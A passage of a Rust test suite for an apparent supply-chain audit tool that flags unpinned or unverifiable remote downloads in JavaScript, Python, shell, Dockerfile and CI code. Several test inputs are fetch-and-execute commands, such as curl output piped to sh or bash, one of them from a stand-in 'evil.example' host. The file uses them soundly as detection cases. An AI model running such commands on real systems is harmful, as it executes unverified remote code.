            "x.js",
            "",
            &mut js,
            &Config::default(),
        );
        let mut py = AuditCollector::new(false);
        scan_py_content(
            &format!("requests.get(\"{url}\")\n"),
            "x.py",
            "",
            &mut py,
            &Config::default(),
        );
        for collector in [js, py] {
            let descriptions: Vec<_> = collector
                .findings
                .iter()
                .map(|finding| finding.description.as_str())
                .collect();
            assert_eq!(descriptions.len(), 1, "{descriptions:?}");
            assert_eq!(collector.findings[0].severity, "high");
        }
    }

    #[test]
    fn js_scan_interpolated_template_fetch_is_dynamic() {
        let mut c = AuditCollector::new(false);
        scan_js_content(
            "fetch(`${base}/latest/tool`);",
            "test.js",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.findings[0].description.contains("latest"));
    }

    #[test]
    fn js_scan_requires_a_lexical_sink_name() {
        let mut c = AuditCollector::new(false);
        scan_js_content(
            "forgot(endpoint); const text = 'fetch(endpoint)'; function fetch(value) {}",
            "test.js",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn js_scan_checks_qualified_and_later_same_line_sinks() {
        let mut c = AuditCollector::new(false);
        scan_js_content(
            "fetch('https://example.com/v1.2.3/metadata'); globalThis.fetch(process.env.PAYLOAD_URL);",
            "test.js",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.findings[0].description.contains("could not be verified"));
    }

    #[test]
    fn js_scan_skips_unresolved_sinks_in_minified_bundles() {
        let mut c = AuditCollector::new(false);
        let content = format!("{};fetch(e,t)", "x".repeat(MINIFIED_LINE_THRESHOLD + 1));
        scan_js_content(&content, "dist/index.js", "", &mut c, &DEFAULT_CONFIG);
        assert!(c.findings.is_empty());
    }

    #[test]
    fn js_scan_skips_unresolved_sinks_in_compiled_distribution_files() {
        let mut c = AuditCollector::new(false);
        scan_js_content(
            "fetch(endpoint);",
            "owner/action (dist/index.js)",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn js_scan_recognizes_esbuild_bundle_outside_dist() {
        let mut c = AuditCollector::new(false);
        let bundle = "var __esm = helper;\nvar __commonJS = helper;\nvar __toESM = helper;\n// node_modules/client/index.js\nfetch(endpoint);";
        scan_js_content(
            bundle,
            "owner/action (lib/entry-points.js)",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());

        let mut literal = AuditCollector::new(false);
        let bundle = "var __esm = helper;\nvar __commonJS = helper;\nvar __toESM = helper;\n// node_modules/client/index.js\nconst endpoint = 'https://example.com/latest/tool';\nfetch(endpoint);";
        scan_js_content(
            bundle,
            "owner/action (lib/entry-points.js)",
            "",
            &mut literal,
            &DEFAULT_CONFIG,
        );
        assert_eq!(literal.findings.len(), 1);

        let mut inert_comments = AuditCollector::new(false);
        scan_js_content(
            "// var __esm = helper;\n// var __commonJS = helper;\n// var __toESM = helper;\nfetch(process.env.URL);",
            "owner/action (lib/client.js)",
            "",
            &mut inert_comments,
            &DEFAULT_CONFIG,
        );
        assert_eq!(inert_comments.findings.len(), 1);

        let mut inert_template = AuditCollector::new(false);
        scan_js_content(
            "const fixture = `\nvar __esm = helper;\nvar __commonJS = helper;\nvar __toESM = helper;\n`;\nfetch(process.env.URL);",
            "owner/action (lib/client.js)",
            "",
            &mut inert_template,
            &DEFAULT_CONFIG,
        );
        assert_eq!(inert_template.findings.len(), 1);

        let mut inert_nested_template = AuditCollector::new(false);
        scan_js_content(
            r#"const fixture = `${`
var __esm = helper;
var __commonJS = helper;
var __toESM = helper;
`}`;
fetch(process.env.URL);"#,
            "owner/action (lib/client.js)",
            "",
            &mut inert_nested_template,
            &DEFAULT_CONFIG,
        );
        assert_eq!(inert_nested_template.findings.len(), 1);

        let mut inert_nested_template_with_regex = AuditCollector::new(false);
        scan_js_content(
            r#"const fixture = `${/}/ && `
var __esm = helper;
var __commonJS = helper;
var __toESM = helper;
`}`;
fetch(process.env.URL);"#,
            "owner/action (lib/client.js)",
            "",
            &mut inert_nested_template_with_regex,
            &DEFAULT_CONFIG,
        );
        assert_eq!(inert_nested_template_with_regex.findings.len(), 1);

        let mut inert_dead_code = AuditCollector::new(false);
        scan_js_content(
            "if (false) {\nvar __esm = helper;\nvar __commonJS = helper;\nvar __toESM = helper;\n}\nfetch(process.env.URL);",
            "owner/action (lib/client.js)",
            "",
            &mut inert_dead_code,
            &DEFAULT_CONFIG,
        );
        assert_eq!(inert_dead_code.findings.len(), 1);

        let mut inert_dead_code_with_regex = AuditCollector::new(false);
        scan_js_content(
            "if (false) {\n/}/;\nvar __esm = helper;\nvar __commonJS = helper;\nvar __toESM = helper;\n}\nfetch(process.env.URL);",
            "owner/action (lib/client.js)",
            "",
            &mut inert_dead_code_with_regex,
            &DEFAULT_CONFIG,
        );
        assert_eq!(inert_dead_code_with_regex.findings.len(), 1);
    }

    #[test]
    fn js_scan_follows_literal_binding_in_compiled_distribution_files() {
        let mut c = AuditCollector::new(false);
        scan_js_content(
            "const endpoint = 'https://example.com/latest/tool';\nfetch(endpoint);",
            "owner/action (dist/index.js)",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(
            c.findings[0]
                .description
                .contains("bound to an external URL")
        );
    }

    #[test]
    fn js_scan_follows_literal_binding_on_minified_line() {
        let mut c = AuditCollector::new(false);
        let content = format!(
            "const endpoint='https://example.com/latest/tool';{};fetch(endpoint)",
            "x".repeat(MINIFIED_LINE_THRESHOLD + 1)
        );
        scan_js_content(&content, "dist/index.js", "", &mut c, &DEFAULT_CONFIG);
        assert_eq!(c.findings.len(), 1);
        assert!(
            c.findings[0]
                .description
                .contains("bound to an external URL")
        );
    }

    #[test]
    fn a_source_too_costly_to_follow_leaves_coverage_incomplete() {
        let chain: String = (0..60)
            .map(|index| {
                let next = format!("...a{}", index + 1);
                format!("const a{index} = [{next}, {next}];\n")
            })
            .collect();
        let run =
            "require('child_process').spawnSync('tool', a0);\nfetch('https://example.com/tool');";
        let block = |shell: &str, content: String| WorkflowRunBlock {
            line: 1,
            content,
            working_directory: None,
            shell: Some(shell.to_string()),
        };
        for (content, complete) in [
            (format!("{chain}{run}"), false),
            (format!("const a0 = ['x'];\n{run}"), true),
        ] {
            let mut collector = AuditCollector::new(false);
            let scanned = scan_run_block(
                &block("node", content),
                "ci.yml",
                "",
                &mut collector,
                &DEFAULT_CONFIG,
                &mut ShellScanState::default(),
            );
            assert_eq!(scanned, complete);
            assert!(!collector.unread_source);
            assert_eq!(collector.findings.len(), 1);
        }
    }

    #[test]
    fn js_scan_compiled_binding_analysis_handles_generated_syntax() {
        for source in [
            "const a=0,endpoint='https://example.com/install';fetch(endpoint)",
            "const $u='https://example.com/install';fetch($u)",
            "const u='https:\\x2f\\x2fexample.com/install';fetch(u)",
            "const u='https:\\u002f\\u002fexample.com/install';fetch(u)",
            "const u='https:\\u{2f}\\u{2f}example.com/install';fetch(u)",
            "const endpoint='https://example.com/install';fetch (endpoint)",
            "const endpoint='https://example.com/install';axios.get /* call */ (endpoint)",
        ] {
            let mut c = AuditCollector::new(true);
            scan_js_content(
                source,
                "owner/action (dist/index.js)",
                "",
                &mut c,
                &DEFAULT_CONFIG,
            );
            assert_eq!(c.findings.len(), 1, "source: {source}");
            assert!(c.allowed.is_empty(), "source: {source}");
        }
    }

    #[test]
    fn js_scan_escaped_direct_literal_and_template_expression_are_scanned() {
        for source in [
            "fetch('https:\\x2f\\x2fexample.com/install')",
            "const endpoint='https://example.com/install';const result=`${fetch(endpoint)}`;",
        ] {
            let mut c = AuditCollector::new(false);
            scan_js_content(
                source,
                "owner/action (dist/index.js)",
                "",
                &mut c,
                &DEFAULT_CONFIG,
            );
            assert_eq!(c.findings.len(), 1, "source: {source}");
        }

        let mut inert = AuditCollector::new(false);
        scan_js_content(
            "const endpoint='https://example.com/install';const text=`fetch(endpoint)`;",
            "owner/action (dist/index.js)",
            "",
            &mut inert,
            &DEFAULT_CONFIG,
        );
        assert!(inert.findings.is_empty());
    }

    #[test]
    fn js_scan_compiled_binding_invalidation_is_scope_and_comment_aware() {
        let mut c = AuditCollector::new(true);
        scan_js_content(
            "const endpoint='https://example.com/install';\n// endpoint = sanitize(endpoint)\nfunction f(endpoint) { return endpoint; }\nmalfunction(endpoint);\nfetch(endpoint);",
            "owner/action (dist/index.js)",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());

        for shadow in [
            "const endpoint='https://example.com/v1.2.3/tool';const f=(endpoint)=>fetch(endpoint);",
            "const endpoint='https://example.com/v1.2.3/tool';const f=({endpoint})=>fetch(endpoint);",
        ] {
            let mut c = AuditCollector::new(true);
            scan_js_content(
                shadow,
                "owner/action (dist/index.js)",
                "",
                &mut c,
                &DEFAULT_CONFIG,
            );
            assert!(c.findings.is_empty(), "source: {shadow}");
            assert!(c.allowed.is_empty(), "source: {shadow}");
        }

        for outer_reference in [
            "const endpoint='https://example.com/install';function f(unused=endpoint){fetch(endpoint)}f();",
            "const key='https://example.com/install';function f({key: local}){fetch(key)}f({});",
        ] {
            let mut c = AuditCollector::new(false);
            scan_js_content(
                outer_reference,
                "owner/action (dist/index.js)",
                "",
                &mut c,
                &DEFAULT_CONFIG,
            );
            assert_eq!(c.findings.len(), 1, "source: {outer_reference}");
        }

        let mut typed_shadow = AuditCollector::new(true);
        scan_js_content(
            "const local='https://example.com/v1.2.3/tool';function f({key: local, other}: Props){fetch(local)};f(input);",
            "owner/action (dist/index.js)",
            "",
            &mut typed_shadow,
            &DEFAULT_CONFIG,
        );
        assert!(typed_shadow.findings.is_empty());
        assert!(typed_shadow.allowed.is_empty());

        let mut chained = AuditCollector::new(true);
        scan_js_content(
            "const endpoint='https://example.com/v1.2.3/tool';sink = endpoint = process.env.URL;fetch(endpoint);",
            "owner/action (dist/index.js)",
            "",
            &mut chained,
            &DEFAULT_CONFIG,
        );
        assert!(chained.allowed.is_empty());

        for shadow in [
            "const endpoint='https://example.com/v1.2.3/tool';class A { m(endpoint) { fetch(endpoint); } }",
            "const endpoint='https://example.com/v1.2.3/tool';\nfunction f(\n endpoint\n) {\n fetch(endpoint);\n}",
        ] {
            let mut c = AuditCollector::new(true);
            scan_js_content(
                shadow,
                "owner/action (dist/index.js)",
                "",
                &mut c,
                &DEFAULT_CONFIG,
            );
            assert!(c.findings.is_empty(), "source: {shadow}");
            assert!(c.allowed.is_empty(), "source: {shadow}");
        }
    }

    #[test]
    fn js_scan_compiled_multiline_bound_sink_is_not_suppressed() {
        let mut c = AuditCollector::new(false);
        scan_js_content(
            "const endpoint='https://example.com/install';\nfetch(\n  endpoint\n);",
            "owner/action (dist/index.js)",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);

        let mut parenthesized = AuditCollector::new(false);
        scan_js_content(
            "const endpoint='https://example.com/install';\nfetch(\n (\n endpoint\n));",
            "owner/action (dist/index.js)",
            "",
            &mut parenthesized,
            &DEFAULT_CONFIG,
        );
        assert_eq!(parenthesized.findings.len(), 1);

        let mut direct = AuditCollector::new(false);
        scan_js_content(
            "fetch(\n  'https://example.com/install'\n);",
            "owner/action (dist/index.js)",
            "",
            &mut direct,
            &DEFAULT_CONFIG,
        );
        assert_eq!(direct.findings.len(), 1);

        let mut versioned = AuditCollector::new(true);
        scan_js_content(
            "const endpoint='https://example.com/v1.2.3/tool';\nfetch(\n  endpoint\n);",
            "owner/action (dist/index.js)",
            "",
            &mut versioned,
            &DEFAULT_CONFIG,
        );
        assert!(versioned.findings.is_empty());
        assert_eq!(versioned.allowed.len(), 1);
    }

    #[test]
    fn js_scan_multiline_sinks_wait_for_their_first_argument() {
        for source in [
            "fetch(\n  'https://example.com/v1.2.3/tool',\n  options\n);",
            "const endpoint = 'https://example.com/v1.2.3/tool';\nfetch(\n  endpoint,\n  options\n);",
        ] {
            let mut c = AuditCollector::new(true);
            scan_js_content(source, "src/index.js", "", &mut c, &DEFAULT_CONFIG);
            assert!(c.findings.is_empty(), "source: {source}");
            assert_eq!(c.allowed.len(), 1, "source: {source}");
        }

        for source in [
            "fetch(\n  'https://example.com/tool',\n  options\n);",
            "const endpoint = 'https://example.com/tool';\nfetch(\n  endpoint,\n  options\n);",
        ] {
            let mut c = AuditCollector::new(false);
            scan_js_content(source, "src/index.js", "", &mut c, &DEFAULT_CONFIG);
            assert_eq!(c.findings.len(), 1, "source: {source}");
            assert_eq!(
                c.findings[0].line,
                Some(if source.starts_with("fetch") { 1 } else { 2 }),
                "source: {source}"
            );
        }

        for source in [
            "fetch(\n  'https://example.com/releases/latest/tool'\n);",
            "const endpoint = 'https://example.com/releases/latest/tool';\nfetch(\n  endpoint\n);",
            "fetch(\n  'https://example.com/v1.2.3/releases/' +\n  'latest/tool'\n);",
        ] {
            let mut c = AuditCollector::new(false);
            scan_js_content(source, "src/index.js", "", &mut c, &DEFAULT_CONFIG);
            assert_eq!(c.findings.len(), 1, "source: {source}");
            assert_eq!(c.findings[0].severity, "high", "source: {source}");
        }

        let mut shadowed = AuditCollector::new(true);
        scan_js_content(
            "const endpoint = 'https://example.com/v1.2.3/tool';\nfunction load(endpoint) {\n  fetch(\n    endpoint\n  );\n}",
            "src/index.js",
            "",
            &mut shadowed,
            &DEFAULT_CONFIG,
        );
        assert_eq!(shadowed.findings.len(), 1);
        assert!(shadowed.allowed.is_empty());

        for arrow in [
            "const endpoint = 'https://example.com/v1.2.3/tool';\nconst load = endpoint =>\n  fetch(\n    endpoint\n  );",
            "const endpoint = 'https://example.com/v1.2.3/tool';\nconst load = (endpoint) =>\n  fetch(\n    endpoint\n  );",
        ] {
            let mut c = AuditCollector::new(true);
            scan_js_content(arrow, "src/index.js", "", &mut c, &DEFAULT_CONFIG);
            assert_eq!(c.findings.len(), 1, "source: {arrow}");
            assert!(c.allowed.is_empty(), "source: {arrow}");
        }
    }

    #[test]
    fn js_scan_keeps_unresolved_sinks_in_typescript_source() {
        let mut c = AuditCollector::new(false);
        scan_js_content(
            "fetch(endpoint);",
            "owner/action (src/index.ts)",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
    }

    #[test]
    fn js_scan_marks_unresolved_dynamic_fetch_as_a_finding() {
        let mut c = AuditCollector::new(false);
        scan_js_content(
            "fetch(process.env.DOWNLOAD_URL);",
            "test.js",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.findings[0].description.contains("could not be verified"));
    }

    #[test]
    fn js_scan_marks_multiline_fetch_as_unresolved() {
        let mut c = AuditCollector::new(false);
        scan_js_content(
            "fetch(\n  endpoint\n);",
            "test.js",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].line, Some(1));
    }

    #[test]
    fn js_scan_unversioned_got_and_http_get_are_findings() {
        let mut c = AuditCollector::new(true);
        scan_js_content(
            r#"
const a = await got("https://example.com/api/data");
http.get("http://example.com/install.sh", cb);
https.get("https://example.com/install.sh", cb);
"#,
            "test.js",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 3);
        assert!(c.allowed.is_empty());
        assert!(
            c.findings
                .iter()
                .any(|f| f.description.contains("got() request"))
        );
        assert!(
            c.findings
                .iter()
                .any(|f| f.description.contains("http.get()"))
        );
    }

    #[test]
    fn js_scan_got_method_and_require_http_get_are_findings() {
        let mut c = AuditCollector::new(true);
        scan_js_content(
            r#"
const a = await got.get("https://example.com/api/data");
const b = require("http").get("http://example.com/install.sh", cb);
const d = require("node:https").get("https://example.com/install.sh", cb);
"#,
            "test.js",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 3);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_pipe_to_sh_versioned_still_high() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -sSL https://example.com/releases/download/v1.2.3/install.sh | sh",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1, "expected exactly one finding");
        assert_eq!(c.findings[0].severity, "high");
        assert!(c.findings[0].description.contains("piped to shell"));
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_pipe_to_sh_not_suppressed_by_checksum() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -sSL https://example.com/install.sh | sh\nsha256sum -c checksums.txt",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        // Pipe-to-shell is exempt: the payload is never written to disk, so a
        // nearby checksum cannot verify it. The finding stands at high severity.
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
    }

    #[test]
    fn shell_scan_pipe_to_sh_deduplicates_with_latest_pattern() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -L https://example.com/releases/latest/install.sh | sh",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
        assert!(c.findings[0].description.contains("piped to shell"));
    }

    #[test]
    fn shell_scan_proc_sub_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "bash <(curl -L https://example.com/install.sh)",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
        assert!(c.findings[0].description.contains("process substitution"));
    }

    #[test]
    fn dockerfile_scan_pipe_shell_escalates_to_high() {
        let mut c = AuditCollector::new(false);
        scan_dockerfile_content(
            "FROM ubuntu:22.04\nRUN curl -sSL https://example.com/install.sh | sh\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
        assert!(c.findings[0].description.contains("piped to shell"));
    }

    #[test]
    fn dockerfile_scan_pipe_shell_across_continuation() {
        // RUN instructions lean on backslash continuations — the fetch and
        // the pipe may sit on different physical lines.
        let mut c = AuditCollector::new(false);
        scan_dockerfile_content(
            "FROM ubuntu:22.04\nRUN curl -sSL https://example.com/install.sh \\\n    | sh\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
        assert_eq!(c.findings[0].line, Some(2));
    }

    #[test]
    fn dockerfile_scan_from_platform_latest_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_dockerfile_content(
            "FROM --platform=linux/amd64 node:latest\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
    }

    #[test]
    fn dockerfile_scan_add_unversioned_url_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_dockerfile_content(
            "FROM ubuntu:22.04\nADD https://example.com/install.tar.gz /tmp/\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "medium");
        assert!(c.findings[0].description.contains("ADD with URL source"));
    }

    #[test]
    fn dockerfile_scan_add_versioned_url_is_allowed() {
        let mut c = AuditCollector::new(true);
        scan_dockerfile_content(
            "FROM ubuntu:22.04\nADD https://example.com/releases/download/v1.2.3/install.tar.gz /tmp/\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "versioned URL");
    }

    #[test]
    fn dockerfile_scan_add_data_format_url_is_allowed() {
        let mut c = AuditCollector::new(true);
        scan_dockerfile_content(
            "FROM ubuntu:22.04\nADD https://example.com/config.json /etc/\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "data format URL");
        assert_eq!(c.extra_data_format_allowed, 0);
    }

    #[test]
    fn dockerfile_scan_add_local_src_not_flagged() {
        let mut c = AuditCollector::new(false);
        scan_dockerfile_content(
            "FROM ubuntu:22.04\nADD ./local.tar.gz /tmp/\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_url_exemptions_require_literal_word_boundaries() {
        let config = Config {
            trusted_hosts: vec!["example.com".into()],
            ..Config::default()
        };
        for line in [
            "curl 'https://example.com/data.json'",
            "curl 'https://example.com/$CHANNEL/data.json?limit=1&offset=0'",
        ] {
            let mut literal = AuditCollector::new(true);
            scan_shell_content(line, "test.sh", 1, "", &mut literal, &config);
            assert!(literal.findings.is_empty(), "{line}");
            assert_eq!(literal.trusted_host_allowed, 1, "{line}");
        }
        for line in [
            "curl 'https://example.com/data.json'suffix",
            "curl https://example.com/$CHANNEL/data.json",
            "curl \"https://example.com/${CHANNEL}/data.json\"",
        ] {
            let mut combined = AuditCollector::new(true);
            scan_shell_content(line, "test.sh", 1, "", &mut combined, &config);
            assert_eq!(combined.findings.len(), 1, "{line}");
            assert!(combined.allowed.is_empty(), "{line}");
            assert_eq!(combined.trusted_host_allowed, 0, "{line}");
        }
    }

    #[test]
    fn shell_scan_data_format_url_is_allowed_not_finding() {
        // Real Homebrew/core workflow line — regression anchor.
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            r#"DATA_30="$(curl -s https://formulae.brew.sh/api/analytics/install/homebrew-core/30d.json)""#,
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "data format URL");
        assert_eq!(c.extra_data_format_allowed, 0);
    }

    #[test]
    fn shell_scan_data_format_url_dropped_without_verbose() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -s https://example.com/config.yaml -o config.yaml",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_non_data_url_still_flagged() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -L https://example.com/install.sh -o install.sh",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
    }

    #[test]
    fn shell_scan_fetch_piped_to_jq_is_allowed_not_finding() {
        // A crates.io registry query: an extensionless JSON API piped to jq.
        // Data, not code — no config needed.
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            r#"LATEST=$(curl -fsSL -H "$UA" "https://crates.io/api/v1/crates/${TOOL}" | jq -r '.crate.max_stable_version')"#,
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "piped to jq");
    }

    #[test]
    fn shell_scan_jq_exemption_does_not_cover_later_fetch() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl https://api.example.com/v1/data | jq . && curl https://evil.example/install.sh",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(
            c.findings[0]
                .description
                .contains("curl fetching URL without version pinning")
        );
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "piped to jq");
    }

    #[test]
    fn shell_scan_fetch_to_jq_then_shell_is_still_pipe_to_shell() {
        // jq anywhere in the pipeline must not downgrade a fetch that ends at a
        // shell — pipe-to-shell pre-empts and fires its own finding.
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -fsSL https://evil.example/c | jq -r .cmd | bash",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.findings[0].description.contains("piped to shell"));
    }

    #[test]
    fn js_scan_data_format_url_is_allowed() {
        let mut c = AuditCollector::new(true);
        scan_js_content(
            r#"const r = await fetch("https://example.com/config.json");"#,
            "test.js",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "data format URL");
        assert_eq!(c.extra_data_format_allowed, 0);
    }

    #[test]
    fn py_scan_data_format_url_is_allowed() {
        let mut c = AuditCollector::new(true);
        scan_py_content(
            r#"r = requests.get("https://example.com/data.json")"#,
            "test.py",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "data format URL");
        assert_eq!(c.extra_data_format_allowed, 0);
    }

    #[test]
    fn py_scan_follows_literal_url_binding() {
        let mut c = AuditCollector::new(true);
        scan_py_content(
            "endpoint = 'https://example.com/install.sh'\nrequests.get(endpoint)",
            "test.py",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(
            c.findings[0]
                .description
                .contains("bound to an external URL")
        );
    }

    #[test]
    fn py_scan_invalidates_literal_binding_after_dynamic_reassignment() {
        let mut c = AuditCollector::new(true);
        scan_py_content(
            "endpoint = 'https://example.com/v1.2.3/tool'\nendpoint = os.environ['DOWNLOAD_URL']\nrequests.get(endpoint)",
            "test.py",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
        assert!(c.findings[0].description.contains("could not be verified"));
    }

    #[test]
    fn py_scan_marks_unresolved_dynamic_fetch_as_a_finding() {
        let mut c = AuditCollector::new(false);
        scan_py_content(
            "requests.get(os.environ['DOWNLOAD_URL'])",
            "test.py",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.findings[0].description.contains("could not be verified"));
    }

    #[test]
    fn py_scan_multiline_sinks_wait_for_their_first_argument() {
        for source in [
            "requests.get(\n    'https://example.com/v1.2.3/tool',\n    timeout=10,\n)",
            "endpoint = 'https://example.com/v1.2.3/tool'\nrequests.get(\n    # preserve source formatting\n    endpoint,\n    timeout=10,\n)",
        ] {
            let mut c = AuditCollector::new(true);
            scan_py_content(source, "src/action.py", "", &mut c, &DEFAULT_CONFIG);
            assert!(c.findings.is_empty(), "source: {source}");
            assert_eq!(c.allowed.len(), 1, "source: {source}");
        }

        for source in [
            "requests.get(\n    'https://example.com/tool',\n    timeout=10,\n)",
            "endpoint = 'https://example.com/tool'\nrequests.get(\n    endpoint,\n    timeout=10,\n)",
        ] {
            let mut c = AuditCollector::new(false);
            scan_py_content(source, "src/action.py", "", &mut c, &DEFAULT_CONFIG);
            assert_eq!(c.findings.len(), 1, "source: {source}");
            assert_eq!(
                c.findings[0].line,
                Some(if source.starts_with("requests") { 1 } else { 2 }),
                "source: {source}"
            );
        }

        for source in [
            "requests.get(\n    'https://example.com/releases/latest/tool'\n)",
            "endpoint = 'https://example.com/releases/latest/tool'\nrequests.get(\n    endpoint\n)",
            "requests.get(\n    'https://example.com/v1.2.3/releases/'\n    'latest/tool'\n)",
        ] {
            let mut c = AuditCollector::new(false);
            scan_py_content(source, "src/action.py", "", &mut c, &DEFAULT_CONFIG);
            assert_eq!(c.findings.len(), 1, "source: {source}");
            assert_eq!(c.findings[0].severity, "high", "source: {source}");
        }

        for source in [
            "endpoint = 'https://example.com/v1.2.3/tool'\ndef load(endpoint):\n    return requests.get(\n        endpoint\n    )",
            "endpoint = 'https://example.com/v1.2.3/tool'\ndef load(\n    endpoint: str,\n):\n    return requests.get(\n        endpoint\n    )",
        ] {
            let mut c = AuditCollector::new(true);
            scan_py_content(source, "src/action.py", "", &mut c, &DEFAULT_CONFIG);
            assert_eq!(c.findings.len(), 1, "source: {source}");
            assert!(c.allowed.is_empty(), "source: {source}");
        }
    }

    #[test]
    fn shell_scan_honors_extra_data_formats() {
        let config = Config {
            extra_data_formats: vec!["proto".to_string()],
            ..Config::default()
        };
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -sSL https://example.com/api.proto -o schema.proto",
            "test.sh",
            1,
            "",
            &mut c,
            &config,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, REASON_EXTRA_DATA_FORMAT);
        assert_eq!(c.extra_data_format_allowed, 1);
    }

    #[test]
    fn shell_scan_non_configured_extension_still_flagged() {
        let config = Config {
            extra_data_formats: vec!["proto".to_string()],
            ..Config::default()
        };
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -L https://example.com/install.sh -o install.sh",
            "test.sh",
            1,
            "",
            &mut c,
            &config,
        );
        assert_eq!(c.findings.len(), 1);
    }

    #[test]
    fn shell_scan_trusted_host_is_allowed() {
        let config = Config {
            trusted_hosts: vec!["artifacts.example.com".to_string()],
            ..Config::default()
        };
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -L https://artifacts.example.com/install.sh -o install.sh",
            "test.sh",
            1,
            "",
            &mut c,
            &config,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "trusted host");
        assert_eq!(c.trusted_host_allowed, 1);
    }

    #[test]
